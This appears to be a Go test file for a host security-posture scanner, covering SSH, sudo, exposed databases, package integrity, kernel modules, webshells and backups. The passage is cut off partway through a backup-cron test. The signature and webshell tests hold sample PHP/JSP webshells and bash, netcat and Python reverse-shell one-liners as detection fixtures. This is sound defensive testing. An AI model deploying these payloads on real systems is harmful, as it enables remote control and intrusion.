package posture

import (
	"context"
	"errors"
	"fmt"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/onuragtas/openlog/agents/security/internal/pkgdb"
	"github.com/onuragtas/openlog/libs/release/sensorevent"
)

// fake is a host made of files.
type fake struct {
	t *testing.T
	*Host
	now time.Time
	pid int
}

func newFake(t *testing.T, files map[string]string) *fake {
	f := &fake{t: t, now: time.Unix(1_800_000_000, 0), pid: 100}
	root, err := filepath.EvalSymlinks(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	f.Host = &Host{Root: root, Now: func() time.Time { return f.now }, Packages: func() packages { return fakePackages{} }}
	f.put("/proc/stat", "cpu 1\nbtime 1799000000\n")
	f.put("/proc/1/cgroup", "0::/init.scope\n")
	f.put("/proc/1/cmdline", "/sbin/init")
	f.put("/proc/1/stat", "1 (systemd) S 0 1 1 0 -1 0 0 0 0 0 0 0 0 0 20 0 1 0 1 0")
	f.link("/proc/1/ns/net", "net:[1]")
	f.put("/proc/1/net/route", "Iface\tDestination\tGateway \tFlags\tRefCnt\tUse\tMetric\tMask\t\tMTU\tWindow\tIRTT\ndocker0\t000011AC\t00000000\t0001\t0\t0\t0\t0000FFFF\t0\t0\t0\neth0\t0002000A\t00000000\t0001\t0\t0\t0\t00FFFFFF\t0\t0\t0\n")
	f.put("/proc/1/net/fib_trie", "Local:\n  +-- 0.0.0.0/0 3 0 5\n     |-- 127.0.0.1\n        /32 host LOCAL\n     |-- 172.17.0.1\n        /32 host LOCAL\n     |-- 192.0.2.7\n        /32 host LOCAL\n")
	for p, s := range files {
		f.put(p, s)
	}
	return f
}

func (f *fake) put(p, s string) {
	f.t.Helper()
	full := f.abs(p)
	if err := os.MkdirAll(filepath.Dir(full), 0o755); err != nil {
		f.t.Fatal(err)
	}
	if err := os.WriteFile(full, []byte(s), 0o644); err != nil {
		f.t.Fatal(err)
	}
}

func (f *fake) link(p, to string) {
	f.t.Helper()
	full := f.abs(p)
	if err := os.MkdirAll(filepath.Dir(full), 0o755); err != nil {
		f.t.Fatal(err)
	}
	if err := os.Symlink(to, full); err != nil {
		f.t.Fatal(err)
	}
}

// age sets the time of a file.
func (f *fake) age(p string, d time.Duration) {
	f.t.Helper()
	if err := os.Chtimes(f.abs(p), f.now.Add(-d), f.now.Add(-d)); err != nil {
		f.t.Fatal(err)
	}
}

// proc starts a process that listens on addresses such as "0100007F:18EB", in a container when there is an id.
func (f *fake) proc(container, comm string, args []string, listen ...string) int {
	f.t.Helper()
	f.pid++
	dir := fmt.Sprintf("/proc/%d/", f.pid)
	f.put(dir+"cmdline", strings.Join(args, "\x00")+"\x00")
	f.put(dir+"stat", fmt.Sprintf("%d (%s) S 1 1 1 0 -1 0 0 0 0 0 0 0 0 0 20 0 1 0 100 0", f.pid, comm))
	group, ns := "0::/system.slice/x.service\n", "net:[1]"
	if container != "" {
		group, ns = "0::/system.slice/docker-"+container+".scope\n", "net:["+container[:4]+"]"
		f.put(dir+"net/fib_trie", "  |-- 172.17.0.9\n     /32 host LOCAL\n")
	}
	f.put(dir+"cgroup", group)
	f.link(dir+"ns/net", ns)
	table := "  sl  local_address rem_address   st\n"
	for i, l := range listen {
		f.link(fmt.Sprintf("%sfd/%d", dir, i+3), fmt.Sprintf("socket:[%d%d]", f.pid, i))
		table += fmt.Sprintf("   %d: %s 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 %d%d 1\n", i, l, f.pid, i)
	}
	f.put(dir+"net/tcp", table)
	if len(listen) == 0 {
		f.put(dir+"fd/x", "")
	}
	return f.pid
}

// check runs one check and returns "state object" of what it found.
func (f *fake) check(name string) ([]string, sensorevent.Posture) {
	f.t.Helper()
	i := slices.IndexFunc(Checks(), func(c Check) bool { return c.Name == name })
	p, ok := f.Run(context.Background(), Checks()[i])
	if !ok {
		f.t.Fatalf("%s: nothing to report", name)
	}
	var out []string
	for _, it := range p.Items {
		out = append(out, strings.TrimSpace(it.State+" "+it.Object))
	}
	return out, p
}

func (f *fake) want(name string, want ...string) sensorevent.Posture {
	f.t.Helper()
	got, p := f.check(name)
	if p.Error != "" || !p.Complete {
		f.t.Errorf("%s did not run: %s", name, p.Error)
	}
	if !slices.Equal(got, want) {
		f.t.Errorf("%s:\n got %q\nwant %q\nnotes %q", name, got, want, p.Notes)
	}
	return p
}

type fakePackages struct {
	shipped []pkgdb.ShippedFile
	owners  map[string]string
	busy    bool
}

func (fakePackages) Kind() string  { return "dpkg" }
func (fakePackages) Stamp() string { return "1" }
func (p fakePackages) Busy() bool  { return p.busy }
func (p fakePackages) Shipped(context.Context, []string) ([]pkgdb.ShippedFile, error) {
	return p.shipped, nil
}
func (p fakePackages) Owners(context.Context, []string) (map[string]string, error) {
	return p.owners, nil
}

func TestEveryCheckIsNamedOnBothSides(t *testing.T) {
	var have []string
	for _, c := range Checks() {
		have = append(have, c.Name)
	}
	want := slices.Clone(sensorevent.Checks)
	slices.Sort(have)
	slices.Sort(want)
	if !slices.Equal(have, want) {
		t.Fatalf("%q, want %q", have, want)
	}
}

// ---- ssh ----

const debianSSH = `Include /etc/ssh/sshd_config.d/*.conf
#PermitRootLogin prohibit-password
#PasswordAuthentication yes
KbdInteractiveAuthentication no
UsePAM yes
X11Forwarding yes
AcceptEnv LANG LC_*
Subsystem	sftp	/usr/lib/openssh/sftp-server
# Example
#Match User anoncvs
`

func TestSSH(t *testing.T) {
	const pam = "@include common-auth\n"
	for name, tc := range map[string]struct {
		files map[string]string
		want  []string
	}{
		"as Debian and Ubuntu install it": {map[string]string{}, nil},
		"a cloud image":                   {map[string]string{"/etc/ssh/sshd_config.d/60-cloudimg-settings.conf": "PasswordAuthentication no\n"}, nil},
		"root and passwords":              {map[string]string{"/etc/ssh/sshd_config": debianSSH + "PermitRootLogin yes\nPasswordAuthentication yes\n"}, []string{"ssh_password sshd", "ssh_root_login sshd"}},
		"the first value counts, and the files of the directory come first": {map[string]string{"/etc/ssh/sshd_config": debianSSH + "PermitRootLogin yes\n",
			"/etc/ssh/sshd_config.d/10-x.conf": "PermitRootLogin no\n", "/etc/ssh/sshd_config.d/20-x.conf": "PermitRootLogin yes\n"}, nil},
		"written with = and quotes":                {map[string]string{"/etc/ssh/sshd_config": "permitrootlogin=\"yes\" # for now\nPasswordAuthentication = no\nKbdInteractiveAuthentication no\n"}, []string{"ssh_root_login sshd"}},
		"passwords through PAM":                    {map[string]string{"/etc/ssh/sshd_config": "PasswordAuthentication no\nUsePAM yes\n", "/etc/pam.d/sshd": pam}, []string{"ssh_password sshd"}},
		"PAM that asks for a code only":            {map[string]string{"/etc/ssh/sshd_config": "PasswordAuthentication no\nUsePAM yes\n", "/etc/pam.d/sshd": "auth required pam_google_authenticator.so\n#@include common-auth\n"}, nil},
		"a password that is asked for after a key": {map[string]string{"/etc/ssh/sshd_config": "PasswordAuthentication yes\nAuthenticationMethods publickey,password\n"}, nil},
		"some addresses": {map[string]string{"/etc/ssh/sshd_config": debianSSH + "PasswordAuthentication no\nMatch Address 192.0.2.0/24\n  PermitRootLogin yes\n  PasswordAuthentication yes\n"},
			[]string{"ssh_partly Match Address 192.0.2.0/24", "ssh_partly Match Address 192.0.2.0/24"}},
		"a block for everybody overrules": {map[string]string{"/etc/ssh/sshd_config": "PermitRootLogin yes\nPasswordAuthentication yes\nMatch all\n PermitRootLogin no\n PasswordAuthentication no\n KbdInteractiveAuthentication no\n"}, nil},
		"a block for root":                {map[string]string{"/etc/ssh/sshd_config": "PasswordAuthentication no\nMatch User root,admin\n PermitRootLogin yes\n"}, []string{"ssh_root_login sshd"}},
		"a block for somebody else":       {map[string]string{"/etc/ssh/sshd_config": "PasswordAuthentication no\nMatch User git\n PermitRootLogin yes\n"}, nil},
		"a block ends with its file": {map[string]string{"/etc/ssh/sshd_config.d/a.conf": "Match User git\n PasswordAuthentication no\n", "/etc/ssh/sshd_config": debianSSH + "PermitRootLogin yes\n"},
			[]string{"ssh_root_login sshd"}},
		"root is not among the users": {map[string]string{"/etc/ssh/sshd_config": "PermitRootLogin yes\nPasswordAuthentication no\nAllowUsers alice bob@192.0.2.1\n"}, nil},
		"root's group is":             {map[string]string{"/etc/ssh/sshd_config": "PermitRootLogin yes\nPasswordAuthentication no\nAllowGroups ssh\n", "/etc/group": "root:x:0:\nssh:x:110:root\n"}, []string{"ssh_root_login sshd"}},
	} {
		t.Run(name, func(t *testing.T) {
			f := newFake(t, map[string]string{"/usr/sbin/sshd": "", "/etc/ssh/sshd_config": debianSSH})
			for p, s := range tc.files {
				f.put(p, s)
			}
			f.want(sensorevent.CheckSSH, tc.want...)
		})
	}
	t.Run("options of the command line come first", func(t *testing.T) {
		f := newFake(t, map[string]string{"/usr/sbin/sshd": "", "/etc/ssh/sshd_config": "PermitRootLogin no\n", "/etc/ssh/other": "PermitRootLogin yes\nPasswordAuthentication yes\n"})
		f.proc("", "sshd", []string{"sshd: /usr/sbin/sshd -D -f /etc/ssh/other -o PasswordAuthentication=no [listener] 0 of 10-100 startups"})
		f.want(sensorevent.CheckSSH, "ssh_root_login sshd")
	})
	t.Run("none installed", func(t *testing.T) { newFake(t, nil).want(sensorevent.CheckSSH) })
	t.Run("the default is said and not reported", func(t *testing.T) {
		f := newFake(t, map[string]string{"/usr/sbin/sshd": "", "/etc/ssh/sshd_config": debianSSH})
		if p := f.want(sensorevent.CheckSSH); len(p.Notes) != 1 || !strings.Contains(p.Notes[0], "PasswordAuthentication is not set") {
			t.Fatalf("%q", p.Notes)
		}
	})
}

// ---- sudo ----

func TestSudo(t *testing.T) {
	const ubuntu = "Defaults\tenv_reset\nDefaults\tmail_badpass\nroot\tALL=(ALL:ALL) ALL\n%admin ALL=(ALL) ALL\n%sudo\tALL=(ALL:ALL) ALL\n@includedir /etc/sudoers.d\n"
	for name, tc := range map[string]struct {
		rule string
		want []string
	}{
		"as it is installed":   {"", nil},
		"a person":             {"alice ALL=(ALL) NOPASSWD: ALL", []string{"sudo_no_password alice"}},
		"a group":              {"%sudo ALL=(ALL:ALL) NOPASSWD:ALL", []string{"sudo_no_password group sudo"}},
		"single commands":      {"alice ALL=(root) NOPASSWD: /usr/bin/systemctl restart shop, /usr/bin/ALL", nil},
		"ALL after another":    {"alice ALL = NOPASSWD: /bin/ls, \\\n  ALL", []string{"sudo_no_password alice"}},
		"ALL with a password":  {"alice ALL = NOPASSWD: /bin/ls, PASSWD: ALL", nil},
		"as another user":      {"alice ALL=(postgres) NOPASSWD: ALL", nil},
		"root":                 {"root ALL=(ALL) NOPASSWD: ALL", nil},
		"an alias":             {"ops ALL=NOPASSWD: EVERY\nOPS ALL = NOPASSWD:SETENV: EVERY\nUser_Alias OPS = bob, carol\nCmnd_Alias EVERY = ALL", []string{"sudo_no_password bob", "sudo_no_password carol", "sudo_no_password ops"}},
		"nobody is asked":      {"Defaults !authenticate", []string{"sudo_no_password everybody"}},
		"one is not asked":     {"Defaults:alice env_keep+=X, !authenticate", []string{"sudo_no_password alice"}},
		"a comment":            {"#alice ALL=(ALL) NOPASSWD: ALL\nbob ALL=(ALL) ALL # NOPASSWD: ALL", nil},
		"a user by number":     {"#1000 ALL=(ALL) NOPASSWD: ALL", []string{"sudo_no_password #1000"}},
		"a second host":        {"alice web1 = /bin/ls : web2 = NOPASSWD: ALL", []string{"sudo_no_password alice"}},
		"a group with a blank": {`"%domain admins" ALL=(ALL) NOPASSWD: ALL`, []string{"sudo_no_password group domain admins"}},
	} {
		t.Run(name, func(t *testing.T) {
			f := newFake(t, map[string]string{"/etc/sudoers": ubuntu, "/etc/sudoers.d/README": "# nothing\n", "/etc/sudoers.d/x": tc.rule + "\n", "/etc/sudoers.d/old.bak": "mallory ALL=NOPASSWD:ALL\n"})
			f.want(sensorevent.CheckSudo, tc.want...)
		})
	}
	t.Run("the account of a cloud image is a note", func(t *testing.T) {
		f := newFake(t, map[string]string{"/etc/sudoers": ubuntu, "/etc/sudoers.d/90-cloud-init-users": "# Created by cloud-init v. 24.1 on Fri, 01 Jan 2027\n\n# User rules for ubuntu\nubuntu ALL=(ALL) NOPASSWD:ALL\n"})
		if p := f.want(sensorevent.CheckSudo); len(p.Notes) != 1 {
			t.Fatalf("%q", p.Notes)
		}
	})
	t.Run("not installed", func(t *testing.T) { newFake(t, nil).want(sensorevent.CheckSudo) })
}

// ---- secrets ----

func TestSecretArgs(t *testing.T) {
	for cmd, want := range map[string][]string{
		"redis-server --requirepass hunter2":                                                         {"--requirepass"},
		"app --db-password=hunter2 --verbose":                                                        {"--db-password"},
		"java -Xmx1g -Dapp.token=abc123 -jar x.jar":                                                  {"-Dapp.token"},
		"worker postgres://app:hunter2@db.example.com/shop":                                          {"a URL with a password"},
		"env DATABASE_URL=mysql://a:hunter2@db/x app":                                                {"DATABASE_URL (a URL with a password)"},
		"mysqldump -uroot -phunter2 shop":                                                            {"-p"},
		"env API_KEY=abc app":                                                                        {"API_KEY"},
		"app --password-file /run/secrets/db --token-path=/x":                                        nil,
		"app --password=/run/secrets/db":                                                             nil,
		"app --password $DB_PASSWORD --secret=${X} --token=***":                                      nil,
		"docker login --password-stdin":                                                              nil,
		"app --token --verbose":                                                                      nil,
		"app --no-password --enable-token=true --allow-empty-password=x":                             nil,
		"openssl enc -pass env:KEY":                                                                  nil,
		"ssh -p2222 host.example.com":                                                                nil,
		"nginx: master process /usr/sbin/nginx -g daemon off;":                                       nil,
		"/usr/bin/dockerd -H fd:// --containerd=/run/containerd/containerd.sock":                     nil,
		"/usr/bin/docker-proxy -proto tcp -host-ip 0.0.0.0 -host-port 6379 -container-ip 172.17.0.2": nil,
		"curl https://example.com/?a=b":                                                              nil,
		"kubelet --authentication-token-webhook=true --bypass x":                                     nil,
	} {
		if got := secretArgs(strings.Fields(cmd)); !slices.Equal(got, want) {
			t.Errorf("%s: %q, want %q", cmd, got, want)
		}
	}
}

func TestSecretsNeverShowTheValue(t *testing.T) {
	f := newFake(t, nil)
	f.proc("", "app", []string{"/opt/app/app", "--password=hunter2", "amqp://u:hunter2@mq.example.com"})
	p := f.want(sensorevent.CheckSecrets, "secret_in_arguments app", "secret_in_arguments app")
	if s := fmt.Sprint(p); strings.Contains(s, "hunter2") {
		t.Fatal(s)
	}
	f.now = time.Unix(1799000000, 0).Add(time.Minute) // the program has just been started
	f.want(sensorevent.CheckSecrets)
}

// ---- databases ----

const ctr = "aaaabbbbccccddddaaaabbbbccccddddaaaabbbbccccddddaaaabbbbccccdddd"

func (f *fake) docker(name, ports string) {
	f.put("/var/lib/docker/containers/"+ctr+"/config.v2.json", `{"Name":"/`+name+`","Created":"2027-01-01T00:00:00Z","State":{"StartedAt":"2027-01-01T00:00:00Z"},
		"Config":{"Image":"redis:7","Env":["SECRET=hunter2"]},"NetworkSettings":{"Ports":`+ports+`}}`)
}

func TestDatabasesThatAreAsked(t *testing.T) {
	const everywhere, loopback, bridge = "00000000:18EB", "0100007F:18EB", "010011AC:18EB"
	for name, tc := range map[string]struct {
		container, ports, listen string
		answer                   answer
		want                     []string
		asked                    string
	}{
		"as Debian and Ubuntu install it":   {listen: loopback, answer: lets},
		"on the address of the bridge only": {listen: bridge, answer: lets},
		"open":                              {listen: everywhere, answer: lets, want: []string{"database_exposed Redis"}, asked: "192.0.2.7:6379"},
		"with a password":                   {listen: everywhere, answer: asks, want: []string{"database_reachable Redis"}, asked: "192.0.2.7:6379"},
		"no answer":                         {listen: everywhere, answer: unknown, asked: "192.0.2.7:6379"},
		"a container":                       {container: ctr, ports: `{"6379/tcp":null}`, listen: everywhere, answer: lets},
		"a container, published":            {container: ctr, ports: `{"6379/tcp":[{"HostIp":"0.0.0.0","HostPort":"6390"}]}`, listen: everywhere, answer: lets, want: []string{"database_exposed Redis in container cache"}, asked: "172.17.0.9:6379"},
		"a container, published locally":    {container: ctr, ports: `{"6379/tcp":[{"HostIp":"127.0.0.1","HostPort":"6390"}]}`, listen: everywhere, answer: lets},
		"a container, another port":         {container: ctr, ports: `{"8001/tcp":[{"HostIp":"0.0.0.0","HostPort":"8001"}]}`, listen: everywhere, answer: lets},
	} {
		t.Run(name, func(t *testing.T) {
			f := newFake(t, nil)
			if tc.container != "" {
				f.docker("cache", tc.ports)
			}
			f.proc(tc.container, "redis-server", []string{"redis-server *:6379"}, tc.listen)
			asked := ""
			f.Ask = func(_ context.Context, _, addr string) answer { asked = addr; return tc.answer }
			f.want(sensorevent.CheckDatabases, tc.want...)
			if asked != tc.asked {
				t.Errorf("asked %q, want %q", asked, tc.asked)
			}
		})
	}
	t.Run("what gives no answer stays what it was", func(t *testing.T) {
		f, now := newFake(t, nil), lets
		f.proc("", "redis-server", []string{"redis-server *:6379"}, everywhere)
		f.Ask = func(context.Context, string, string) answer { return now }
		f.want(sensorevent.CheckDatabases, "database_exposed Redis")
		now = unknown
		f.want(sensorevent.CheckDatabases, "database_exposed Redis")
		now = asks
		f.want(sensorevent.CheckDatabases, "database_reachable Redis")
		now = unknown
		f.want(sensorevent.CheckDatabases, "database_reachable Redis")
	})
}

func TestMongo(t *testing.T) {
	for name, tc := range map[string]struct {
		args   []string
		config string
		want   answer
	}{
		"nothing switches it on":   {[]string{"mongod", "--bind_ip_all"}, "", lets},
		"by option":                {[]string{"mongod", "--auth", "--bind_ip_all"}, "", asks},
		"by file":                  {[]string{"/usr/bin/mongod", "--config", "/etc/mongod.conf"}, "net:\n  port: 27017\nsecurity:\n  authorization: enabled\n", asks},
		"by key file":              {[]string{"/usr/bin/mongod", "--config", "/etc/mongod.conf"}, "security:\n  keyFile: /etc/key\n", asks},
		"a file that says nothing": {[]string{"/usr/bin/mongod", "-f", "/etc/mongod.conf"}, "net:\n  port: 27017\n#security:\n", lets},
		"a file that is not there": {[]string{"/usr/bin/mongod", "-f", "/etc/other.conf"}, "", unknown},
		"the old format":           {[]string{"/usr/bin/mongod", "-f", "/etc/mongod.conf"}, "port = 27017\nauth = true\n", asks},
	} {
		f := newFake(t, map[string]string{"/etc/mongod.conf": tc.config})
		if got := f.mongo(&database{process: process{args: tc.args}}); got != tc.want {
			t.Errorf("%s: %v, want %v", name, got, tc.want)
		}
	}
}

func TestPostgresTrust(t *testing.T) {
	const image = "local all all trust\nhost all all 127.0.0.1/32 trust\nhost all all ::1/128 trust\nlocal replication all trust\nhost replication all 127.0.0.1/32 trust\n"
	for name, tc := range map[string]struct {
		hba  string
		want answer
	}{
		"the official image":            {image + "\nhost all all all scram-sha-256\n", asks},
		"the official image without":    {image + "\nhost all all all trust\n", lets},
		"Debian":                        {"local all postgres peer\nlocal all all peer\nhost all all 127.0.0.1/32 scram-sha-256\n", asks},
		"a network":                     {"host all all 10.0.0.0/8 trust\n", lets},
		"a mask":                        {"host all all 192.0.2.0 255.255.255.0 trust\n", lets},
		"one machine":                   {"host all all 192.0.2.4/32 trust\n", asks},
		"a line before it decides":      {"host all all 0.0.0.0/0 scram-sha-256\nhost all all 0.0.0.0/0 trust\n", asks},
		"a line before it for one user": {"host all bob 0.0.0.0/0 reject\nhost all all 0.0.0.0/0 trust\n", lets},
		"in a comment":                  {"#host all all 0.0.0.0/0 trust\n", asks},
	} {
		if got := pgTrusts(tc.hba); got != tc.want {
			t.Errorf("%s: %v, want %v", name, got, tc.want)
		}
	}
	// Where Debian keeps the file, and where postgresql.conf says that it is.
	f := newFake(t, map[string]string{"/etc/postgresql/16/main/postgresql.conf": "hba_file = '/etc/postgresql/16/main/pg_hba.conf' # x\n", "/etc/postgresql/16/main/pg_hba.conf": "host all all all trust\n"})
	d := &database{process: process{args: []string{"/usr/lib/postgresql/16/bin/postgres", "-D", "/var/lib/postgresql/16/main", "-c", "config_file=/etc/postgresql/16/main/postgresql.conf"}}}
	if got := f.postgres(d); got != lets {
		t.Errorf("%v", got)
	}
}

func TestLinksInAContainerStayInIt(t *testing.T) {
	f := newFake(t, map[string]string{"/ctr/real/my.cnf": "inside", "/etc/my.cnf": "outside", "/real/my.cnf": "outside"})
	f.link("/ctr/etc/mysql", "/real")
	f.link("/ctr/up", "../../../../etc")
	for _, p := range []string{"/etc/mysql/my.cnf"} {
		if b, err := readIn(f.abs("/ctr"), p, 100); err != nil || string(b) != "inside" {
			t.Errorf("%s: %q %v", p, b, err)
		}
	}
	if _, err := readIn(f.abs("/ctr"), "/up/my.cnf", 100); err == nil {
		t.Error("left the container")
	}
}

// ---- integrity ----

func TestPackageFiles(t *testing.T) {
	f := newFake(t, map[string]string{"/usr/sbin/sshd": "abc", "/usr/bin/ps": "changed", "/usr/bin/ok": "abc", "/usr/lib/x86_64-linux-gnu/security/pam_unix.so": "1", "/usr/lib/x86_64-linux-gnu/security/pam_helper.so": "1"})
	f.link("/bin", "usr/bin") // packages name either
	const abc = "900150983cd24fb0d6963f7d28e17f72"
	db := fakePackages{shipped: []pkgdb.ShippedFile{{Package: "openssh-server", Path: "/usr/sbin/sshd", Digest: abc}, {Package: "procps", Path: "/bin/ps", Digest: abc},
		{Package: "procps", Path: "/usr/bin/gone", Digest: abc}}, owners: map[string]string{"/usr/lib/x86_64-linux-gnu/security/pam_unix.so": "libpam-modules"}}
	f.Packages = func() packages { return db }
	f.want(sensorevent.CheckPackages, "package_file_modified /usr/bin/ps", "pam_module_unowned /usr/lib/x86_64-linux-gnu/security/pam_helper.so")
	// In the middle of an upgrade the files and the database disagree, and nothing is said.
	db.busy = true
	if _, ok := f.Run(context.Background(), Check{Name: "packages", run: (*Host).packageFiles}); ok {
		t.Fatal("reported during an upgrade")
	}
}

func TestKernelModules(t *testing.T) {
	dep := "kernel/fs/ext4/ext4.ko.zst: x\nupdates/dkms/nvidia.ko: y\nextra/own-mod.ko: \n"
	files := map[string]string{"/proc/sys/kernel/tainted": "12289\n", "/proc/sys/kernel/random/boot_id": "b1\n", "/proc/sys/kernel/osrelease": "6.8.0\n", "/lib/modules/6.8.0/modules.dep": dep,
		"/sys/module/ext4/taint": "\n", "/sys/module/nvidia/taint": "POE\n", "/var/lib/dkms/nvidia/550/6.8.0/x86_64/module/nvidia.ko": "", "/sys/module/own_mod/taint": "OE\n"}
	f := newFake(t, files)
	f.Packages = func() packages {
		return fakePackages{owners: map[string]string{"/usr/src/nvidia-550/dkms.conf": "nvidia-dkms"}}
	}
	f.want(sensorevent.CheckKernel, "kernel_module own_mod")

	// Both are unloaded; the sensor has seen them, so the trace they left is explained until the next boot.
	for _, m := range []string{"nvidia", "own_mod"} {
		if err := os.RemoveAll(f.abs("/sys/module/" + m)); err != nil {
			t.Fatal(err)
		}
	}
	f.want(sensorevent.CheckKernel)
	f.put("/proc/sys/kernel/random/boot_id", "b2\n")
	f.want(sensorevent.CheckKernel, "kernel_taint_unexplained kernel")
	f.put("/proc/sys/kernel/tainted", "1\n") // a proprietary module of the distribution
	f.want(sensorevent.CheckKernel)
}

// ---- code ----

func TestSignatures(t *testing.T) {
	for code, want := range map[string]bool{
		`<?php @eval($_POST['x']);`:                                              true,
		`<?php eval(base64_decode($_POST["x"]));`:                                true,
		`<?php system($_GET['cmd']." 2>&1");`:                                    true,
		"<?php echo `$_GET[c]`;":                                                 true,
		`<?php $_GET['f']($_POST['a']);`:                                         true,
		`<?php eval(gzinflate(base64_decode('abc')));`:                           true,
		`<?php assert(file_get_contents('php://input'));`:                        true,
		`<% Runtime.getRuntime().exec(request.getParameter("c")); %>`:            true,
		`<%eval(Request.Item["pass"],"unsafe");%>`:                               true,
		`<?php $pdo->exec($_POST['x']); curl_exec($_GET['x']);`:                  false,
		`<?php $x = trim($_POST['x']); if (isset($_GET['a'])) { exec('ls'); }`:   false,
		`<?php function system($a) {} echo $_GET['a'];`:                          false,
		`<?php $tpl = base64_decode($row['x']); eval('?>' . $tpl);`:              false,
		`<script>var m = /a/.exec("<%= request.getParameter("q") %>");</script>`: false,
		`<?php call_user_func($handlers[$_GET['action']]);`:                      false,
		`bash -i >& /dev/tcp/192.0.2.1/4444 0>&1`:                                false, // in a web directory it is text
	} {
		if got := signatureOf([]byte(code), true, false) != ""; got != want {
			t.Errorf("%s: %v", code, got)
		}
	}
	for text, want := range map[string]bool{
		"bash -i >& /dev/tcp/192.0.2.1/4444 0>&1": true, "nc 192.0.2.1 4444 -e /bin/sh": true, "nc -lvp 4444 -e /bin/bash": true,
		"import socket,os\ns=socket.socket(1)\nos.dup2(s.fileno(),0)\nimport pty;pty.spawn('/bin/bash')": true,
		"exec 3<>/dev/tcp/localhost/80; echo >&3":                                                        false, "#!/bin/bash -i\necho": false, "\x7fELF\x00bash -i >& /dev/tcp/1/1": false,
	} {
		if got := signatureOf([]byte(text), false, true) != ""; got != want {
			t.Errorf("%s: %v", text, got)
		}
	}
}

func TestWebshells(t *testing.T) {
	const shell = `<?php system($_GET['c']);`
	f := newFake(t, map[string]string{"/var/www/html/index.php": "<?php echo 1;", "/var/www/html/up/a.php": shell, "/var/www/html/notes.txt": shell, "/tmp/s": shell, "/root/a.php": shell, "/tmp/decoy.php": shell})
	f.Decoys = []string{"/tmp/decoy.php"}
	f.docker("shop", "{}")
	pid := f.proc(ctr, "php-fpm", []string{"php-fpm: master"})
	f.put(fmt.Sprintf("/proc/%d/root/var/www/html/b.php", pid), shell)
	f.want(sensorevent.CheckWebshells, "webshell /tmp/s", "webshell /var/www/html/up/a.php", "webshell shop: /var/www/html/b.php")
}

func TestContainerCode(t *testing.T) {
	f := newFake(t, nil)
	f.docker("shop", "{}") // created years before the files of this test are
	pid := f.proc(ctr, "php-fpm", []string{"php-fpm: master"})
	const upper = "/var/lib/docker/overlay2/x/diff"
	f.put(fmt.Sprintf("/proc/%d/mountinfo", pid), "1 2 0:1 / / rw - overlay overlay rw,lowerdir=/l,upperdir="+upper+",workdir=/w\n")
	for _, p := range []string{"/var/www/html/new.php", "/opt/x.sh", "/var/www/html/var/cache/prod/c.php", "/var/www/html/storage/framework/views/v.php", "/app/__pycache__/x.py", "/usr/lib/python3/a.py",
		"/tmp/libsnappy.so", "/var/log/a.log", "/etc/nginx/conf.d/default.conf"} {
		f.put(upper+p, "x")
	}
	f.want(sensorevent.CheckContainerCode, "container_code shop: /opt/x.sh", "container_code shop: /var/www/html/new.php")
	for i := range 12 {
		f.put(fmt.Sprintf("%s/srv/%d.php", upper, i), "x")
	}
	f.want(sensorevent.CheckContainerCode, "container_code shop: many files")
	// The start script of the image wrote them.
	now := time.Now().UTC().Format(time.RFC3339)
	f.put("/var/lib/docker/containers/"+ctr+"/config.v2.json", `{"Name":"/shop","Created":"`+now+`","State":{"StartedAt":"`+now+`"}}`)
	f.want(sensorevent.CheckContainerCode)
}

// ---- backups, services ----

func systemd(timers, services string) func(context.Context, ...string) (string, error) {
	return func(_ context.Context, args ...string) (string, error) {
		if args[len(args)-1] == "*.timer" {
			return timers, nil
		}
		return services, nil
	}
}

const stockTimers = "Id=dpkg-db-backup.timer\nUnit=dpkg-db-backup.service\nActiveState=active\nUnitFileState=enabled\n\nId=apt-daily.timer\nUnit=apt-daily.service\nActiveState=active\nUnitFileState=enabled\n"
const stockServices = "Id=dpkg-db-backup.service\nResult=exit-code\nExecMainStatus=1\nExecStart={ path=/usr/libexec/dpkg/dpkg-db-backup }\n"

func TestBackupTimers(t *testing.T) {
	f := newFake(t, map[string]string{"/etc/crontab": "17 * * * * root cd / && run-parts --report /etc/cron.hourly\n", "/var/backups/dpkg.status.0": "x"})
	f.Systemctl = systemd(stockTimers, stockServices)
	f.want(sensorevent.CheckBackups) // as it is installed
	f.Systemctl = systemd(stockTimers+"\nId=nightly.timer\nUnit=nightly.service\nActiveState=active\nUnitFileState=enabled\n\nId=borgmatic.timer\nUnit=borgmatic.service\nActiveState=inactive\nUnitFileState=disabled\n\nId=db-backup.timer\nUnit=db-backup.service\nActiveState=inactive\nUnitFileState=enabled\n",
		stockServices+"\nId=nightly.service\nResult=exit-code\nExecMainStatus=3\nExecStart={ path=/usr/bin/restic ; argv[]=/usr/bin/restic backup /srv }\n")
	f.want(sensorevent.CheckBackups, "backup_failed nightly.timer", "backup_stale db-backup.timer")
	f.Systemctl = func(context.Context, ...string) (string, error) { return "", errors.New("no bus") }
	if got, p := f.check(sensorevent.CheckBackups); got != nil || p.Complete || p.Error == "" {
		t.Fatalf("a check that failed said that it was complete: %+v", p)
	}
}

func TestBackupFiles(t *testing.T) {
	day := 24 * time.Hour
	f := newFake(t, nil)
	daily := func(dir string, newest int) {
		for i := range 6 {
			p := fmt.Sprintf("%s/db-%d.sql.gz", dir, i)
			f.put(p, "x")
			f.age(p, time.Duration(newest+i)*day)
		}
	}
	daily("/backup", 0)
	daily("/srv/backup", 9)
	f.put("/opt/old/backup/manual.tar", "x") // made once, by hand
	f.age("/opt/old/backup/manual.tar", 400*day)
	f.put("/home/alice/backups/now.dump", "")
	if err := os.Chmod(f.abs("/backup"), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.Chmod(f.abs("/opt/old"), 0o700); err != nil {
		t.Fatal(err)
	}
	// Directories above are open, so what is in /srv/backup can be read by everybody.
	for d := f.Root; strings.HasPrefix(d, filepath.Dir(f.Root)) && d != filepath.Dir(f.Root); d = filepath.Dir(d) {
		_ = os.Chmod(d, 0o755)
	}
	f.want(sensorevent.CheckBackups, "backup_failed /home/alice/backups", "backup_readable /srv/backup", "backup_stale /srv/backup")
}

func TestBackupCron(t *testing.T) {
	f := newFake(t, map[string]string{"/etc/cron.d/a": "PATH=/usr/bin\n0 3 * * * root /opt/pg_backup.sh >> /var/log/pg.log 2>&1\n", "/var/spool/cron/crontabs/alice": "@daily /home/alice/mysqldump.sh\n0 4 * * 0 restic backup /srv > /var/log/r.log\n",
		"/opt/pg_backup.sh": "", "/var/log/pg.log": "", "/var/log/r.log": ""})
	f.age("/etc/cron.d/a", 99*24*time.Hour)
